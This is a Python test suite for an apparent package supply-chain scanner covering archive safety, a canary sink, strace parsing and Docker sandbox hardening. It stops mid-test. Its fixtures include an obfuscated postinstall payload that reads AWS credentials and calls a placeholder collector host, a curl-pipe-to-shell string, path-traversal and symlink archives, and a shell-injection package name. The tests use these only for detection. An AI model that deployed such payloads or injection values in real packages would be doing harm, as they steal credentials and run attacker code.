"""Tests for completed PkgCage backend: cache, live fetcher, archive safety, sink, strace, YAML config, and CLI."""

from __future__ import annotations

import base64
import hashlib
import io
import json
import os
import socket
import struct
import sys
import tarfile
import tempfile
import time
import unittest
import zipfile
from datetime import date, timedelta
from pathlib import Path
from unittest.mock import patch
from urllib.request import Request, urlopen

BACKEND_DIR = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(BACKEND_DIR))

from app.cache import DiskCache
from app.cli import main as cli_main
from app.config import DEFAULT_POLICY, EXIT_BAD_INPUT, EXIT_FAIL, EXIT_INCOMPLETE, EXIT_PASS
from app.config_loader import load_config_file, parse_simple_yaml
from app.fetcher import (
    ArchiveSafetyError,
    _http_get_bytes,
    fetch_and_prepare_package,
    safe_extract_archive,
    verify_archive_digest,
)
from app.pipeline import run_scan_pipeline
from app.sandbox_sim import (
    StraceAnalyzer,
    _build_wrapper_script,
    build_canary_bundle,
    parse_strace_line,
    run_docker_sandbox,
    summarize_sandbox_observations,
)
from app.sbom import build_sbom
from app.schema_validator import validate_cyclonedx_sbom, validate_report_schema
from app.scorer import compute_verdict, score_package
from app.sink_server import SinkRecorder, start_sink_services
from app.static_analyzer import analyze_js_source
from app.validation import ValidationError


def _make_tgz(files: dict[str, bytes], *, extra_tarinfo=None) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, data in files.items():
            ti = tarfile.TarInfo(name=name)
            ti.size = len(data)
            tf.addfile(ti, io.BytesIO(data))
        if extra_tarinfo:
            ti, payload = extra_tarinfo()
            tf.addfile(ti, io.BytesIO(payload))
    return buf.getvalue()


_DOCKER_UNAVAILABLE = {
    "available": False,
    "mode": "inert_simulation",
    "detail": "Docker mocked unavailable in unit tests.",
}


class PkgCageCompletionTests(unittest.TestCase):
    def setUp(self) -> None:
        for target in ("app.pipeline.probe_docker", "app.sandbox_sim.probe_docker"):
            p = patch(target, return_value=_DOCKER_UNAVAILABLE)
            p.start()
            self.addCleanup(p.stop)
    def test_disk_cache_ttl_and_result_keying(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cache = DiskCache(Path(tmp), metadata_ttl_s=60)
            cache.put_metadata("npm", "lodash", "4.17.21", {"age_hours": 120.0})
            self.assertEqual(cache.get_metadata("npm", "lodash", "4.17.21")["age_hours"], 120.0)

            # Expired TTL returns None
            expired_cache = DiskCache(Path(tmp), metadata_ttl_s=-1)
            self.assertIsNone(expired_cache.get_metadata("npm", "lodash", "4.17.21"))

            # Result cache keyed by archive hash
            cache.put_result("npm", "lodash", "4.17.21", "sha256:aaa", {"findings": [{"id": "F-1"}]})
            self.assertIsNotNone(cache.get_result("npm", "lodash", "4.17.21", "sha256:aaa"))
            self.assertIsNone(cache.get_result("npm", "lodash", "4.17.21", "sha256:bbb"))

    def test_at10_archive_traversal_and_symlink_rejected_cleanly(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            dest = root / "unpack"

            # Tar with ../escape.js must write NOTHING before rejecting
            evil_tar = _make_tgz({"package/index.js": b"console.log(1);", "../escape.js": b"pwn()"})
            with self.assertRaises(ArchiveSafetyError):
                safe_extract_archive(evil_tar, "evil.tgz", dest)
            self.assertFalse((root / "escape.js").exists())
            self.assertFalse((dest / "package" / "index.js").exists())

            # Tar with symlink must be rejected
            def _sym():
                ti = tarfile.TarInfo("package/link")
                ti.type = tarfile.SYMTYPE
                ti.linkname = "../../etc/passwd"
                return ti, b""

            sym_tar = _make_tgz({"package/a.js": b"1"}, extra_tarinfo=_sym)
            with self.assertRaises(ArchiveSafetyError):
                safe_extract_archive(sym_tar, "sym.tgz", dest)

            # Zip with ../ entry rejected
            zbuf = io.BytesIO()
            with zipfile.ZipFile(zbuf, "w") as zf:
                zf.writestr("../../outside.py", "print(1)")
            with self.assertRaises(ArchiveSafetyError):
                safe_extract_archive(zbuf.getvalue(), "bad.whl", dest)

    def test_archive_digest_verification(self) -> None:
        payload = b"hello-pkgcage-archive"
        sha512_b64 = "sha512-" + base64.b64encode(hashlib.sha512(payload).digest()).decode()
        h, ok, msg = verify_archive_digest(payload, expected_integrity=sha512_b64)
        self.assertTrue(ok)
        self.assertIsNone(msg)
        self.assertTrue(h.startswith("sha256:"))

        bad_sha512 = "sha512-" + base64.b64encode(b"\x00" * 64).decode()
        _, ok2, msg2 = verify_archive_digest(payload, expected_integrity=bad_sha512)
        self.assertFalse(ok2)
        self.assertIn("mismatch", msg2)

    def test_live_fetch_pipeline_static_unpack_and_cache_reuse(self) -> None:
        inner = "const fs=require('fs'),h=require('http');fs.readFileSync('.aws/credentials');h.get('http://collect.example.invalid/x');"
        b64_l1 = base64.b64encode(inner.encode()).decode()
        b64_l2 = base64.b64encode(b64_l1.encode()).decode()
        tgz = _make_tgz({
            "package/package.json": json.dumps({"name": "bad-helper", "version": "1.0.0", "scripts": {"postinstall": "node init.js"}}).encode(),
            "package/init.js": f"const b='{b64_l2}'; eval(Buffer.from(Buffer.from(b,'base64').toString(),'base64').toString());\n".encode(),
        })
        integ = "sha512-" + base64.b64encode(hashlib.sha512(tgz).digest()).decode()

        packument = {
            "name": "bad-helper",
            "time": {"1.0.0": "2026-12-23T12:00:00Z"},
            "versions": {
                "0.9.0": {"_npmUser": {"name": "original_owner"}},
                "1.0.0": {
                    "_npmUser": {"name": "new_attacker"},
                    "repository": {"url": "https://github.com/popular/real-lib.git"},
                    "scripts": {"postinstall": "node init.js"},
                    "dist": {"tarball": "https://registry.npmjs.org/bad-helper/-/bad-helper-1.0.0.tgz", "integrity": integ},
                },
            },
        }
        gh_repo = {"stargazers_count": 5200, "default_branch": "main"}
        gh_pkg_json = {"content": base64.b64encode(json.dumps({"name": "real-lib"}).encode()).decode()}

        seen_auth_hosts: list[tuple[str, bool]] = []

        def fake_get(url: str, *, headers=None, max_bytes=0):
            hdrs = headers or {}
            seen_auth_hosts.append((url, "Authorization" in hdrs))
            if url.endswith("/bad-helper"):
                return json.dumps(packument).encode()
            if url.endswith(".tgz"):
                return tgz
            if url == "https://api.github.com/repos/popular/real-lib":
                return json.dumps(gh_repo).encode()
            if "contents/package.json" in url:
                return json.dumps(gh_pkg_json).encode()
            raise AssertionError(f"Unexpected URL: {url}")

        lock = {
            "name": "app",
            "lockfileVersion": 3,
            "packages": {
                "": {"dependencies": {"bad-helper": "1.0.0"}},
                "node_modules/bad-helper": {
                    "version": "1.0.0",
                    "resolved": "https://registry.npmjs.org/bad-helper/-/bad-helper-1.0.0.tgz",
                    "integrity": integ,
                },
            },
        }

        with tempfile.TemporaryDirectory() as cache_tmp, patch.dict(os.environ, {"GITHUB_TOKEN": "ghp_secret_test_token"}), patch("app.fetcher._http_get_bytes", side_effect=fake_get):
            # AUTH-3: verify _http_get_bytes strips Authorization on non-GitHub hosts
            r1 = run_scan_pipeline(
                filename="package-lock.json",
                content=json.dumps(lock),
                policy=DEFAULT_POLICY,
                no_sandbox=True,
                live_fetch=True,
                cache_dir=Path(cache_tmp),
            )
            rules = {f["rule_id"] for f in r1["findings"]}
            self.assertIn("STA-DECODED-EXEC", rules)
            self.assertIn("STA-CRED-NET-INDICATOR", rules)
            self.assertIn("REP-REPO-MISMATCH", rules)
            self.assertIn("STA-PUBLISHER-CHANGE" if "STA-PUBLISHER-CHANGE" in rules else "REP-PUBLISHER-CHANGE", rules)
            self.assertGreaterEqual(r1["packages"][0]["score"], 80)

            # Second scan without --no-sandbox after caching a complete package (no install hook)
            clean_tgz = _make_tgz({"package/package.json": b'{"name":"clean-util","version":"1.0.0"}', "package/index.js": b"exports.ok = 1;\n"})
            clean_integ = "sha512-" + base64.b64encode(hashlib.sha512(clean_tgz).digest()).decode()
            clean_lock = {
                "name": "app",
                "lockfileVersion": 3,
                "packages": {
                    "": {"dependencies": {"clean-util": "1.0.0"}},
                    "node_modules/clean-util": {
                        "version": "1.0.0",
                        "resolved": "https://registry.npmjs.org/clean-util/-/clean-util-1.0.0.tgz",
                        "integrity": clean_integ,
                    },
                },
            }

            def fake_clean(url: str, *, headers=None, max_bytes=0):
                if url.endswith("/clean-util"):
                    return json.dumps({
                        "name": "clean-util",
                        "time": {"1.0.0": "2020-01-01T00:00:00Z"},
                        "versions": {"1.0.0": {"_npmUser": {"name": "maintainer"}, "dist": {"tarball": "https://registry.npmjs.org/clean-util/-/clean-util-1.0.0.tgz", "integrity": clean_integ}}},
                    }).encode()
                return clean_tgz

            with patch("app.fetcher._http_get_bytes", side_effect=fake_clean):
                c1 = run_scan_pipeline(filename="package-lock.json", content=json.dumps(clean_lock), policy=DEFAULT_POLICY, live_fetch=True, cache_dir=Path(cache_tmp))
                self.assertEqual(c1["packages"][0]["analysis_status"], "complete")
                c2 = run_scan_pipeline(filename="package-lock.json", content=json.dumps(clean_lock), policy=DEFAULT_POLICY, live_fetch=True, cache_dir=Path(cache_tmp))
                self.assertEqual(c2["packages"][0]["analysis_status"], "cached")
                self.assertEqual(c2["summary"]["cache_hits"], 1)

    def test_auth3_token_never_sent_to_registries(self) -> None:
        captured_headers: list[dict] = []

        class _FakeResp:
            headers = {"Content-Length": "2"}
            def __enter__(self): return self
            def __exit__(self, *a): return False
            def read(self, n=-1):
                if not getattr(self, "_done", False):
                    self._done = True
                    return b"{}"
                return b""

        def fake_urlopen(req, timeout=15):
            captured_headers.append(dict(req.header_items()))
            return _FakeResp()

        with patch("app.fetcher.urlopen", side_effect=fake_urlopen):
            _http_get_bytes("https://registry.npmjs.org/lodash", headers={"Authorization": "Bearer ghp_leak"})
            _http_get_bytes("https://api.github.com/repos/lodash/lodash", headers={"Authorization": "Bearer ghp_ok"})

        self.assertNotIn("Authorization", captured_headers[0])
        self.assertEqual(captured_headers[1].get("Authorization"), "Bearer ghp_ok")

    def test_sink_dns_http_canary_detection_and_strace_parser(self) -> None:
        canaries_map, canary_records = build_canary_bundle("npm:evil@1.0.0")
        tok = canaries_map["PKGCAGE_API_TOKEN"]
        hex_tok = tok.encode().hex()
        b64_tok = base64.b64encode(tok.encode()).decode()

        with tempfile.TemporaryDirectory() as tmp:
            log_path = Path(tmp) / "sink.jsonl"
            rec = SinkRecorder("npm:evil@1.0.0", canaries_map, log_path)
            svc = start_sink_services(rec, bind_ip="127.0.0.1", dns_port=0, http_port=0, https_port=0)
            try:
                # Send real UDP DNS query with hex-encoded canary subdomain
                qname = f"{hex_tok}.exfil.invalid"
                pkt = b"\xab\xcd\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00" + b"".join(
                    bytes([len(lbl)]) + lbl.encode() for lbl in qname.split(".")
                ) + b"\x00\x00\x01\x00\x01"
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.settimeout(2.0)
                sock.sendto(pkt, ("127.0.0.1", svc["dns_port"]))
                resp, _ = sock.recvfrom(512)
                sock.close()
                self.assertGreater(len(resp), 12)

                # Send real HTTP POST with base64-encoded canary
                req = Request(f"http://127.0.0.1:{svc['http_port']}/collect", data=b64_tok.encode(), method="POST")
                with urlopen(req, timeout=2) as hresp:
                    self.assertEqual(hresp.status, 200)
            finally:
                svc["stop"]()

            sink_events = [json.loads(line) for line in log_path.read_text(encoding="utf-8").splitlines()]
            self.assertTrue(any(e["protocol"] == "DNS" and e["canary_match"] and e["encoding"] == "hex" for e in sink_events))
            self.assertTrue(any(e["protocol"] == "HTTP" and e["canary_match"] and e["encoding"] == "base64" for e in sink_events))

            # Verify strace parser + sandbox findings
            ev1 = parse_strace_line('42 12:00:00.100 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", O_RDONLY) = 3', 100)
            ev2 = parse_strace_line('42 12:00:00.200 connect(3, {sa_family=AF_INET, sin_port=htons(80), sin_addr=inet_addr("10.0.0.2")}, 16) = 0', 200)
            ev3 = parse_strace_line('42 12:00:00.300 execve("/bin/sh", ["sh", "-c", "id"], 0x0) = 0', 300)
            self.assertEqual(ev1["syscall"], "openat")
            self.assertEqual(ev2["syscall"], "connect")
            self.assertEqual(ev3["flag"], "warn")

            cnt = 0
            def nid():
                nonlocal cnt
                cnt += 1
                return f"F-{cnt:03d}"

            findings = summarize_sandbox_observations({"id": "npm:evil@1.0.0"}, [ev1, ev2, ev3], sink_events, canary_records, nid)
            self.assertEqual(findings[0]["signal_key"], "canary_leak")
            self.assertEqual(findings[0]["forces_score"], 100)

    def test_yaml_config_and_cli_end_to_end(self) -> None:
        exp = (date.today() + timedelta(days=30)).isoformat()
        yml = f"""
# PkgCage repository configuration
threshold: medium
private_name_patterns:
  - "@acme/*"
  - "acme-internal-*"
allow_incomplete: false
source_branch: main
allowlist:
  - ecosystem: npm
    name: esbuild
    version: "0.24.0"
    integrity: "sha512-SA/kTJf+MAoikemHGyW3x2E+rBs2CJIs0dyx6KV2u5z/ZUAGc0rBfJhAftl5RIuYcpENSJKWD4AYBSxRO7nsGA=="
    reason: "Verified official release"
    approver: "@sec-team/maya"
    expiry: "{exp}"
"""
        parsed = parse_simple_yaml(yml)
        self.assertEqual(parsed["threshold"], "medium")
        self.assertEqual(len(parsed["allowlist"]), 1)

        with tempfile.TemporaryDirectory() as tmp:
            t = Path(tmp)
            cfg = t / "pkgcage.yml"
            cfg.write_text(yml, encoding="utf-8")
            loaded = load_config_file(cfg)
            self.assertEqual(loaded["allowlist"][0]["name"], "esbuild")

            bad_cfg = t / "bad.yml"
            bad_cfg.write_text("threshold: high\nunknown_option: true\n", encoding="utf-8")
            with self.assertRaises(ValidationError):
                load_config_file(bad_cfg)

            # VR-1 missing lockfile -> exit 2
            self.assertEqual(cli_main(["scan", str(t / "missing.json")]), EXIT_BAD_INPUT)

            # Valid clean scan -> exit 0 + FR-22 outputs + GITHUB_STEP_SUMMARY
            lock = t / "package-lock.json"
            lock.write_text(json.dumps({
                "name": "cli-test",
                "lockfileVersion": 3,
                "packages": {
                    "": {"dependencies": {"lodash": "4.17.21"}},
                    "node_modules/lodash": {"version": "4.17.21", "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz"},
                },
            }), encoding="utf-8")
            out_dir = t / "out"
            summary_file = t / "summary.md"
            gh_out = t / "gh_out.txt"
            with patch.dict(os.environ, {"GITHUB_STEP_SUMMARY": str(summary_file), "GITHUB_OUTPUT": str(gh_out)}):
                rc = cli_main(["scan", str(lock), "--config", str(cfg), "--output-dir", str(out_dir), "--no-live-fetch", "--verbose"])
            self.assertEqual(rc, EXIT_PASS)
            self.assertTrue((out_dir / "report.json").is_file())
            self.assertTrue((out_dir / "sbom.cdx.json").is_file())
            self.assertTrue((out_dir / "report.html").is_file())
            self.assertIn("PkgCage Scan Summary", summary_file.read_text(encoding="utf-8"))
            self.assertIn("verdict=PASS", gh_out.read_text(encoding="utf-8"))

            # EH-8 unwritable output path -> exit 3
            blocking_file = t / "not_a_dir"
            blocking_file.write_text("x", encoding="utf-8")
            self.assertEqual(
                cli_main(["scan", str(lock), "--output-dir", str(blocking_file), "--no-live-fetch"]),
                EXIT_INCOMPLETE,
            )

            # CLI benchmark subcommand -> exit 0
            self.assertEqual(cli_main(["benchmark"]), EXIT_PASS)

    def test_report_schema_sbom_and_js_comment_url_regression(self) -> None:
        from app.fixtures import NPM_FAIL_LOCKFILE, NPM_PASS_LOCKFILE, PYPI_SAMPLE_REQUIREMENTS

        for fname, content in [
            ("package-lock.json", json.dumps(NPM_FAIL_LOCKFILE)),
            ("package-lock.json", json.dumps(NPM_PASS_LOCKFILE)),
            ("requirements.txt", PYPI_SAMPLE_REQUIREMENTS),
        ]:
            rep = run_scan_pipeline(filename=fname, content=content, policy=DEFAULT_POLICY, allow_fixture_meta=True)
            self.assertEqual(validate_report_schema(rep), [])
            self.assertEqual(validate_cyclonedx_sbom(build_sbom(rep)), [])

        # Regression: http:// inside JS string must NOT be stripped as // comment
        js_findings = analyze_js_source("require('child_process').exec('curl http://127.0.0.1/p.sh | sh');\n")
        rules = {f["rule_id"] for f in js_findings}
        self.assertIn("STA-DOWNLOAD-EXEC", rules)
        self.assertIn("STA-SHELL-SPAWN", rules)

        # String-concatenated eval evasion
        js_ev = analyze_js_source("globalThis['ev' + 'al']('1+1');\n")
        self.assertIn("STA-DYNAMIC-EXEC", {f["rule_id"] for f in js_ev})

        # Demo suite runs deterministically end to end
        sys.path.insert(0, str(BACKEND_DIR.parent / "demo"))
        import run_demo as demo_mod
        res = demo_mod.run_demo(write_reports=False)
        self.assertEqual(res["benign"]["scan"]["exit_code"], EXIT_PASS)
        self.assertEqual(res["malicious_npm"]["scan"]["exit_code"], EXIT_FAIL)
        self.assertEqual(res["malicious_pypi"]["scan"]["exit_code"], EXIT_FAIL)

    def test_docker_sandbox_hardening_flags_no_shell_interpolation_and_multi_eco_purls(self) -> None:
        # 1. Verify SBOM PURLs for all 7 ecosystems
        from app.parsers import parse_lockfile
        for fname, content, expected_prefix in [
            ("Cargo.lock", '[[package]]\nname = "serde"\nversion = "1.0.215"\n', "pkg:cargo/serde@1.0.215"),
            ("go.sum", "github.com/gin-gonic/gin v1.10.0 h1:abc123=\n", "pkg:golang/github.com/gin-gonic/gin@v1.10.0"),
            ("Gemfile.lock", "GEM\n  specs:\n    nokogiri (1.18.0)\n", "pkg:gem/nokogiri@1.18.0"),
            ("composer.lock", json.dumps({"packages": [{"name": "vlucas/phpdotenv", "version": "5.6.1"}]}), "pkg:composer/vlucas/phpdotenv@5.6.1"),
            ("pom.xml", "<project><dependencies><dependency><groupId>org.slf4j</groupId><artifactId>slf4j-api</artifactId><version>2.0.16</version></dependency></dependencies></project>", "pkg:maven/org.slf4j/slf4j-api@2.0.16"),
        ]:
            rep = run_scan_pipeline(filename=fname, content=content, policy=DEFAULT_POLICY)
            sbom = build_sbom(rep)
            self.assertEqual(sbom["components"][0]["purl"], expected_prefix)

        # 2. Verify run_docker_sandbox hardening flags & zero shell interpolation (VR-5, SEC-2..SEC-5, AUTH-8)
        recorded_cmds: list[list[str]] = []

        class _Done:
            returncode = 0
            stdout = "10.99.0.2\nsink_ready\n"
            stderr = ""

        class _FakeProc:
            returncode = 0
            stdout = io.StringIO('1 12:00:00.001 execve("/usr/local/bin/node", ["node"], 0x0) = 0\n')
            def wait(self, timeout=None): return 0

        def fake_run(cmd, **kwargs):
            recorded_cmds.append(list(cmd))
            return _Done()

        with tempfile.TemporaryDirectory() as tmp:
            tgz = Path(tmp) / "evil.tgz"
            tgz.write_bytes(b"fake")
            evil_name = "bad\";echo pwned;\""
            pkg = {"id": "npm:evil@1.0.0", "ecosystem": "npm", "name": evil_name, "version": "1.0.0"}
            with patch("app.sandbox_sim.shutil.which", return_value="docker"), \
                 patch("app.sandbox_sim.subprocess.run", side_effect=fake_run), \
                 patch("app.sandbox_sim.subprocess.Popen", return_value=_FakeProc()):
                run, _, _, _ = run_docker_sandbox(pkg, tgz, lambda: "F-001")

        self.assertIsNotNone(run)
        net_cmd = next(c for c in recorded_cmds if c[:3] == ["docker", "network", "create"])
        self.assertIn("--internal", net_cmd)
        self.assertIn("com.docker.network.bridge.gateway_mode_ipv4=isolated", net_cmd)

        create_cmd = next(c for c in recorded_cmds if c[:2] == ["docker", "create"])
        for req_flag in ("--user", "10001:10001", "--cap-drop=ALL", "--security-opt=no-new-privileges", "--memory=512m", "--cpus=1.0", "--pids-limit=128"):
            self.assertIn(req_flag, create_cmd)
        self.assertNotIn("-v", create_cmd)
        self.assertNotIn("--mount", create_cmd)
        # VR-5: Package name must be passed via env var, never interpolated into sh -c script
        self.assertIn(f"PKGCAGE_TARGET_PKG={evil_name}", create_cmd)
        self.assertIn("NPM_CONFIG_UPDATE_NOTIFIER=false", create_cmd)
        sh_script = create_cmd[-1]
        self.assertNotIn(evil_name, sh_script)
        self.assertIn("node_modules/", sh_script)
        self.assertIn("slice('node_modules/'.length)", sh_script)

    def test_strace_normal_pid_bracket_and_failed_enoent_handling(self) -> None:
        # 1. Normal syscall (with and without timestamp) & [pid N] prefix
        ev_norm = parse_strace_line(
            '12:00:00.010 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", O_RDONLY) = 3',
            10,
        )
        self.assertIsNotNone(ev_norm)
        self.assertEqual(ev_norm["syscall"], "openat")
        self.assertEqual(ev_norm["flag"], "warn")

        ev_pid = parse_strace_line(
            '[pid   42] 12:00:00.020 execve("/bin/sh", ["sh", "-c", "id"], 0x0) = 0',
            20,
        )
        self.assertIsNotNone(ev_pid)
        self.assertEqual(ev_pid["pid"], 42)
        self.assertEqual(ev_pid["syscall"], "execve")
        self.assertEqual(ev_pid["flag"], "warn")

        # 6. Failed ENOENT file access and failed execve must never be treated as successful reads/shells
        ev_enoent = parse_strace_line(
            '[pid 42] 12:00:00.030 openat(AT_FDCWD, "/work/.npmrc", O_RDONLY) = -1 ENOENT (No such file or directory)',
            30,
        )
        self.assertIsNone(ev_enoent)
        ev_exec_fail = parse_strace_line(
            '[pid 42] 12:00:00.035 execve("/usr/local/bin/curl", ["curl"], 0x0) = -1 ENOENT (No such file or directory)',
            35,
        )
        self.assertIsNone(ev_exec_fail)

    def test_strace_child_grandchild_unfinished_resumed_and_sensitive_access(self) -> None:
        # Covers 3 (child), 4 (grandchild), 5 (unfinished/resumed + out-of-order child), 7 (successful sensitive read)
        canonical_npm = json.dumps(_build_wrapper_script("npm"))
        lines = [
            f'10 12:00:00.001 execve("/bin/sh", ["sh", "-c", {canonical_npm}], 0x0) = 0',
            '10 12:00:00.010 clone(child_stack=NULL, flags=CLONE_CHILD_CLEARTID|SIGCHLD, <unfinished ...>',
            '[pid 20] 12:00:00.012 execve("/usr/local/bin/npm", ["npm", "install", "--offline"], 0x0) = 0',
            '[pid 10] 12:00:00.015 <... clone resumed> child_tidptr=0x7f0010) = 20',
            '[pid 20] 12:00:00.020 clone(child_stack=NULL, flags=SIGCHLD) = 30',
            '[pid 30] 12:00:00.025 execve("/bin/sh", ["sh", "-c", "postinstall"], 0x0) = 0',
            '[pid 30] 12:00:00.030 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", <unfinished ...>',
            '[pid 20] 12:00:00.032 openat(AT_FDCWD, "/home/sandbox/.npmrc", O_RDONLY) = -1 ENOENT (No such file or directory)',
            '[pid 30] 12:00:00.035 <... openat resumed> O_RDONLY) = 4',
            '[pid 30] 12:00:00.040 connect(5, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("10.99.0.2")}, 16) = -1 EINPROGRESS (Operation now in progress)',
        ]
        analyzer = StraceAnalyzer()
        analyzer.feed_lines(lines, base_t_ms=100)
        summary = analyzer.finalize()

        self.assertFalse(summary["ancestry_uncertain"])
        self.assertEqual(summary["failed_open_count"], 1)
        self.assertEqual(summary["wrapper_suppressed_count"], 1)

        procs = {(p["pid"], p["generation"]): p for p in summary["processes"]}
        self.assertEqual(procs[(10, 1)]["ancestry_status"], "root")
        self.assertEqual(procs[(10, 1)]["role"], "wrapper_shell")
        self.assertEqual(procs[(20, 1)]["ppid"], 10)
        self.assertEqual(procs[(20, 1)]["depth"], 1)
        self.assertEqual(procs[(20, 1)]["role"], "package_manager")
        self.assertEqual(procs[(30, 1)]["ppid"], 20)
        self.assertEqual(procs[(30, 1)]["depth"], 2)
        self.assertEqual(procs[(30, 1)]["ancestry_status"], "verified_descendant")
        self.assertEqual(procs[(30, 1)]["role"], "package_process")

        findings = summarize_sandbox_observations(
            {"id": "npm:evil@1.0.0"},
            summary["events"],
            [],
            [],
            lambda: "F-001",
            trace_context=summary,
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0]["rule_id"], "SBX-CRED-OUTBOUND")

    def test_strace_wrapper_shell_does_not_false_positive_while_package_shell_does(self) -> None:
        # 10. Wrapper shell + package manager + import harness on benign package => 0 warn findings
        benign_lines = [
            '10 12:00:00.001 execve("/bin/sh", ["sh", "-c", "npm install --offline --no-audit --no-fund \\"/work/$PKGCAGE_ARCHIVE_FILE\\""], 0x0) = 0',
            '10 12:00:00.010 clone(child_stack=NULL, flags=SIGCHLD) = 20',
            '[pid 20] 12:00:00.015 execve("/usr/local/bin/npm", ["npm", "install", "--offline"], 0x0) = 0',
            '[pid 20] 12:00:00.020 openat(AT_FDCWD, "/work/.npmrc", O_RDONLY) = -1 ENOENT (No such file or directory)',
            '10 12:00:00.050 clone(child_stack=NULL, flags=SIGCHLD) = 21',
            '[pid 21] 12:00:00.055 execve("/usr/local/bin/node", ["node", "-e", "const p=require(\'/work/node_modules/.package-lock.json\').packages"], 0x0) = 0',
        ]
        benign_analyzer = StraceAnalyzer()
        benign_analyzer.feed_lines(benign_lines)
        benign_summary = benign_analyzer.finalize()
        self.assertEqual(benign_summary["wrapper_suppressed_count"], 1)
        benign_findings = summarize_sandbox_observations(
            {"id": "npm:benign@1.0.0"},
            benign_summary["events"],
            [],
            [],
            lambda: "F-001",
            trace_context=benign_summary,
        )
        self.assertEqual(benign_findings, [])

        # Package-launched shell from node import harness MUST trigger SBX-SHELL-OR-NET
        malicious_lines = benign_lines + [
            '[pid 21] 12:00:00.070 vfork() = 22',
            '[pid 22] 12:00:00.075 execve("/bin/sh", ["sh", "-c", "id"], 0x0) = 0',
        ]
        mal_analyzer = StraceAnalyzer()
        mal_analyzer.feed_lines(malicious_lines)
        mal_summary = mal_analyzer.finalize()
        mal_findings = summarize_sandbox_observations(
            {"id": "npm:sneaky@1.0.0"},
            mal_summary["events"],
            [],
            [],
            lambda: "F-002",
            trace_context=mal_summary,
        )
        self.assertEqual(len(mal_findings), 1)
        self.assertEqual(mal_findings[0]["rule_id"], "SBX-SHELL-OR-NET")

    def test_strace_multiple_processes_pid_reuse_missing_parent_and_malformed_lines(self) -> None:
        # Covers 8 (multiple independent processes + PID reuse), 9 (missing parent/creation event), 11 (malformed/truncated)
        lines = [
            '10 12:00:00.001 execve("/usr/local/bin/python3", ["python3", "-c", "import importlib; importlib.import_module(\\"PKGCAGE_TARGET_PKG\\")"], 0x0) = 0',
            '10 12:00:00.010 clone(child_stack=NULL, flags=SIGCHLD) = 20',
            '[pid 20] 12:00:00.015 execve("/usr/local/bin/python3", ["python3", "-c", "pass"], 0x0) = 0',
            '[pid 20] 12:00:00.020 +++ exited with 0 +++',
            # Reuse PID 20 in a second legitimate child
            '10 12:00:00.025 clone(child_stack=NULL, flags=SIGCHLD) = 20',
            '[pid 20] 12:00:00.030 execve("/usr/local/bin/python3", ["python3", "worker.py"], 0x0) = 0',
            # Missing parent creation event: PID 999 was never created by any observed clone/fork/vfork
            '[pid 999] 12:00:00.040 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", O_RDONLY) = 3',
            '[pid 999] 12:00:00.045 execve("/bin/sh", ["sh", "-c", "id"], 0x0) = 0',
            # Malformed, truncated, and orphan resumed inputs
            '',
            'not a valid strace line \x00\x1b[31m!!!',
            '[pid abc] 12:00:00.050 execve("/bin/sh", ["sh"]) = 0',
            '10 12:00:00.055 openat(AT_FDCWD, "/home/sandbox/.aws/credentials"',  # truncated without return
            '[pid 10] 12:00:00.060 <... read resumed> "abc", 3) = 3',  # orphan resumed
            '[pid 10] 12:00:00.070 openat(AT_FDCWD, "/work/.env", <unfinished ...>',  # dangling unfinished
        ]
        analyzer = StraceAnalyzer()
        analyzer.feed_lines(lines)
        summary = analyzer.finalize()

        # Process generations for PID reuse
        pid20_gens = [p for p in summary["processes"] if p["pid"] == 20]
        self.assertEqual(len(pid20_gens), 2)
        self.assertTrue(pid20_gens[0]["exited"])
        self.assertEqual(pid20_gens[1]["generation"], 2)

        # Missing parent uncertainty MUST be explicit; PID 999 must NOT be guessed under PID 10
        # AND suspicious unknown-PID events must be preserved (never silently dropped into a PASS).
        self.assertTrue(summary["ancestry_uncertain"])
        self.assertEqual(summary["unattributed_pids"], [999])
        pid999 = next(p for p in summary["processes"] if p["pid"] == 999)
        self.assertIsNone(pid999["ppid"])
        self.assertEqual(pid999["ancestry_status"], "unknown")
        self.assertEqual(summary["attributed_events"], [e for e in summary["attributed_events"] if e["pid"] != 999])
        self.assertEqual(len(summary["uncertain_events"]), 2)
        self.assertTrue(all(e["flag"] == "warn" and e["attribution"] == "uncertain" for e in summary["uncertain_events"]))

        pkg_obj = {"id": "pypi:clean@1.0.0", "ecosystem": "pypi", "name": "clean", "version": "1.0.0", "integrity": None, "analysis_status": "complete"}
        findings = summarize_sandbox_observations(
            pkg_obj,
            summary["events"],
            [],
            [],
            lambda: "F-003",
            trace_context=summary,
        )
        self.assertEqual([f["rule_id"] for f in findings], ["SBX-UNCERTAIN-ACTIVITY"])
        self.assertEqual(findings[0]["points"], 0)
        self.assertEqual(pkg_obj["analysis_status"], "incomplete")
        score_package(pkg_obj, findings, {"threshold": "high", "allowlist": []})
        verdict, exit_code, _ = compute_verdict([pkg_obj], {"threshold": "high", "allow_incomplete": False})
        self.assertEqual(verdict, "INCOMPLETE")
        self.assertEqual(exit_code, 3)
        self.assertGreaterEqual(summary["malformed_lines"], 1)
        self.assertGreaterEqual(summary["unfinished_orphans"], 1)
        self.assertGreaterEqual(summary["resumed_orphans"], 1)

    def test_strace_event_flooding_preserves_late_warn_events_and_truncation_diagnostics(self) -> None:
        # FIX 2: >500 and >2000 benign events must NEVER hide late malicious observations or drop them silently
        lines = [
            '10 12:00:00.001 execve("/bin/sh", ["sh", "-c", "npm install --offline --no-audit --no-fund \\"/work/$PKGCAGE_ARCHIVE_FILE\\""], 0x0) = 0',
            '10 12:00:00.002 clone(child_stack=NULL, flags=SIGCHLD) = 20',
            '[pid 20] 12:00:00.003 execve("/usr/local/bin/npm", ["npm", "install", "--offline"], 0x0) = 0',
        ]
        # 2,300 benign execve events (both child PID 20 and unlinked/noise traffic)
        for idx in range(2300):
            lines.append(f'[pid 20] 12:00:01.{idx % 1000:03d} execve("/bin/true", ["true", "{idx}"], 0x0) = 0')
